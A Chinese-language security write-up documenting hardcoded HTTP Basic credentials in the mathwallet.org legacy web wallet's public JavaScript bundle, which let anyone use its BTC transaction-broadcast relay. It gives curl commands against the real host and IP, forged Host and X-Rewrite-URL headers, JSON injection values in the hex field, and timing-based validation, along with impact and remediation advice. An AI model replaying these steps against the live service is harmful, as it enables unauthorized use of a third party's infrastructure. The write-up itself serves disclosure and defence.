# mathwallet.org 旧版 Web 钱包明文硬编码 BTC 广播 Basic 凭据 → apiBtc/broadcastTx 匿名中继

> 同目标不同面：
> - id 613 `mathwallet-web-wallet-sourcemap-hardcoded-sign-key`：/web、/evm、/polka、/nftwallet 四套构建的 sourcemap + `getCodeTime()` 签名密钥（md5/sha256 取 access code）。
> - id 701 `js-bundle-signkey-cred-live-validation`：硬编码 key/凭据的「阳性 + 缺凭据 + 错凭据 + 非法参数」四件套验证方法论。
> 本条是 `/web/assets/bitcoin-<hash>.js` 里另一类凭据：BTC 广播通道的 HTTP Basic 账号口令，并已在 task#235 完成「服务端活体受理」验证。

## 0. 结论速览（task#235 实测）

- 静态层：匿名 GET `/web/assets/bitcoin-EBrKZk77.js` → 200，198,186B；第 8/9 行明文
  `username:"mathbtc",password:"<REDACTED>"`，并 `btoa(username+":"+password)` 作为 `auth` 随
  `apiBtc/broadcastTx` POST。
- 活体层：`s1.mathwallet.org`（直连 47.251.10.66:80，`Host: s1.mathwallet.org` +
  `X-Rewrite-URL: /apiBtc/broadcastTx`）用该 `auth` + 无效 hex → HTTP 200 / 108B，回吐
  Bitcoin Core 原文 `{"code":-22,"message":"TX decode failed. Make sure the tx has at least one input."}`，
  1.0s（上游往返）。
- 分叉对照：缺 `auth` → 0.36s 本地 `{"errCode":8001,"message":"Invalid Params"}`（无上游往返）；
  错密码 / 错用户名 → 1.22–1.25s 后 42B 空体（带上游往返，在上游侧判定失败）。
- 边界：hex 内嵌 JSON / 结构注入（伪造 `method`）不改变上游解析，两形态与正常 -22 逐字节相同
  ⇒ 不能代调任意 RPC 方法、不能读上游钱包数据。未构造或广播任何可上链交易。
- 定性：**匿名可用的广播中继**（身份冒用 / 配额消耗 / 上游错误原文外带），不是资金面漏洞。
  凭据的 `code/time` 签名密钥同样硬编码在公开 bundle，可被任何人复算，不构成门槛。

## 1. 适用面与前置

- 目标：mathwallet.org 旧版 Web 钱包前端，静态资源目录 `/web/assets/`，文件形如
  `bitcoin-<hash>.js`（实测 `bitcoin-EBrKZk77.js`，198,186 字节）。
- 公开静态资源，**无需账号、Cookie、Token**，匿名 GET 即可。
- 本机配了 HTTP 代理时必须 `--noproxy '*'`，否则拿到代理页或被 TLS 重置，容易判成「文件不存在」。
- 广播面入口：`s1.mathwallet.org`（解析 47.251.10.66:80），路径 `/index.php` +
  `X-Rewrite-URL: /apiBtc/broadcastTx`；等价的直观形式是 `https://s1.mathwallet.org/apiBtc/broadcastTx`。

## 2. 复现步骤

### 2.1 找到并下载前端包

```bash
# 先从首页/子页 HTML 的 <script src> 里找 bitcoin-*.js，hash 随版本变化
curl -sk --noproxy '*' -o bitcoin.js \
  'https://<target>/web/assets/bitcoin-EBrKZk77.js'

wc -c bitcoin.js        # 实测 198186
sha256sum bitcoin.js
head -c 60 bitcoin.js   # 必须是 JS 文本，不是 '{' 也不是 '<!DOCTYPE'
```

### 2.2 提取写死的凭据

```bash
grep -oE 'username:"[^"]*",password:"[^"]*"' bitcoin.js
# 命中：username:"mathbtc",password:"<REDACTED>"
# 原文即明文；本条按脱敏规则不存口令原值，复现时从目标当前 JS 现取
```

原文上下文（第 8 行）：

```js
...,transferring:!1,username:"mathbtc",password:"<REDACTED>",
BITCOIN_49_MAINNET:{messagePrefix:...}
```

### 2.3 证明它是 Basic 认证而非遗留注释

```bash
grep -oE 'apiBtc/[a-zA-Z]+' bitcoin.js
# → apiBtc/broadcastTx
# → apiBtc/getUnspentWeb
```

第 9 行原文：

```js
let O = zr.getCodeTime(),
    C = ss.apiConfig.api + "apiBtc/broadcastTx?v=2.0" + O,
    R = btoa(n.username + ":" + n.password);
Vn.post(C, { hex: m.txHex, auth: R })
```

即：

- 认证方式：`Basic base64(username + ":" + password)`，放在 POST body 的 `auth` 字段（不是标准 Authorization 头）。
- 请求体：`{"hex": <交易原始 hex>, "auth": <base64>}`，JSON 原文。
- `v=2.0` 与 `code/time` 来自 `getCodeTime()`：`code = md5(o + sha256(key + o) + o)`，
  `time = o = 秒级时间戳`；`key` 同样硬编码在公开 bundle（见 613/701），任何人可复算。
- 前端 `Vn.post(url, {...})` 是 Axios，默认发 **JSON**；不要改成真正的 form-urlencoded，否则易得假阴性。

### 2.4 活体验证请求（无效 hex，不会上链）

```bash
# 直连目标 IP，Host / X-Rewrite-URL 走网关改写
curl -sS --noproxy '*' -D- \
  'http://47.251.10.66/index.php?v=2.0&code=<md5>&time=<ts>' \
  -H 'Host: s1.mathwallet.org' \
  -H 'X-Rewrite-URL: /apiBtc/broadcastTx' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary '{"hex":"deadbeef00deadbeef00deadbeef00deadbeef00deadbeef00deadbeef00deadbeef00","auth":"<base64(mathbtc:password)>"}'
```

### 2.5 三态判据（必须看到分叉，否则不算活体）

| 请求变体 | 响应 | 耗时 | 含义 |
|---|---|---|---|
| 正确 auth + 无效 hex | `200` / 108B `{"success":false,"data":{"code":-22},"message":"TX decode failed. Make sure the tx has at least one input."}` | ~1.0–1.4s | 已转发到上游 bitcoind 的 `sendrawtransaction` |
| 去掉 auth | `200` / 68B `{"success":false,"data":{"errCode":8001},"message":"Invalid Params"}` | ~0.36s | 本地参数门，无上游往返 |
| 错密码 / 错用户名 | `200` / 42B `{"success":false,"data":null,"message":""}` | ~1.22–1.25s | 带上游往返，在上游侧判定失败 |

耗时差（0.36s vs 1.0s+）是区分「本地门」与「真转发」最稳的判据；错误凭据明显慢于缺失凭据，
说明 auth 被带到上游侧，而不是在边缘直接丢弃。

### 2.6 能力边界（阴性检查）

- hex 内嵌 JSON / 结构：`"hex":"deadbeef…\", \"method\":\"getblockchaininfo\", \"params\":[], \"junk\":\""`
  以及 `"hex":"deadbeef…}{\"method\":\"getnetworkinfo\"}"`，正确 auth 下均返回**逐字节相同**的
  108B `code:-22` ⇒ 无 method 覆盖、无 chain/blocks/version 等 RPC 字段，不能代调任意上游方法。
- 只读面 `getUnspentWeb` 是本地强校验对照：合法 xpub → `200 {"unspent_outputs":[]}`；
  active 追加 `"` → `Found character that is not allowed in base58`；坏 checksum → `Failed to verify checksum`；
  均 ~0.3s 本地返回，无参数结构注入。

## 3. 影响

- 任何人下载公开 JS 即得到上游 BTC 广播通道的运营账号口令，可绕过前端直接调用广播接口。
- 凭据已被证实**在服务端活体受理**：可借运营主体身份把任意已签名 BTC 交易经目标节点转播，
  在通道侧留下难以归因的调用记录、消耗配额/服务费；响应会外带上游节点错误原文（如 -22）。
- 上限：只能 `broadcastTx`（等价 sendrawtransaction）与只读 `getUnspentWeb`；
  不能改 method、不能读上游钱包数据、未触及资金面。
- 未构造或广播任何可上链交易；所有验证均用必被拒绝的无效 hex。

## 4. 操作纪律

- 验证只用无效 hex（`deadbeef…`），**不要**构造可上链交易，更不要广播真实交易。
- 不要用该凭据查询他人地址 / UTXO。
- 保留完整请求响应与时间线（hdr/body/meta），便于后续复核对账。

## 5. 失败常见原因

- **200 但返回 HTML**：SPA 兜底页面；路径或 hash 写错，回首页 HTML 重新找 `<script src>`。
- **404**：文件名 hash 随版本变化；从 `/web/assets/` 目录清单或首页引用重新取。
- **grep 不到 password**：该构建已把凭据移到服务端，或字段改名；直接搜 `btoa(` 与 `":"` 拼接处。
- **走了本地代理**：表现为 TLS 重置或返回代理页 ⇒ 加 `--noproxy '*'`。
- **正确 auth 仍立刻 Invalid Params（0.36s）**：body 被 form-urlencoded 编码了，改回 JSON 原文。
- **正确 auth 仍 42B 空体**：口令已轮换；重新从当前 bundle 取，或检查是否漏了 `code/time`。

## 6. 修复建议

1. 立即轮换该广播通道账号口令并检查历史调用日志；
2. 广播类上游凭据不得下发前端，改由服务端代理签名（前端只提交 hex，不持有 auth）；
3. 若确需前端直连，改为短时效、按用户绑定的令牌，并在上游设广播额度与地址白名单；
4. 构建流程加入密钥扫描（覆盖 `username:"..",password:".."` 与 `btoa(` 拼接模式）。